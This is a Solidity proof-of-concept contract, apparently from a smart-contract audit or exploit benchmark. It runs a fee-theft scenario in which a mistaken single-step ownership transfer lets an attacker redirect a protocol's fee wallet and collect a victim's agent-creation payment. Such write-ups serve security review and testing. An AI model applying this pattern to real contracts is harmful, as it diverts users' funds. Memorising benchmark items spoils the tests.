// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9108_L00_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_mistake", 1);

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Admin configures payment token and create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves the protocol for normal agent creation.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Legitimate owner mistakenly transfers ownership to attacker (single-step).
        blueprint.transferOwnership(attacker);
        assertEq(blueprint.owner(), attacker, "ownership not transferred");

        // Attacker, now owner, redirects the fee collection wallet to itself.
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);
        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "fee wallet not hijacked");

        // Victim performs a normal agent creation; the fee now flows to the attacker.
        bytes32 pid = keccak256("victim-project");
        vm.prank(victim);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not gain redirected fee");
    }
}
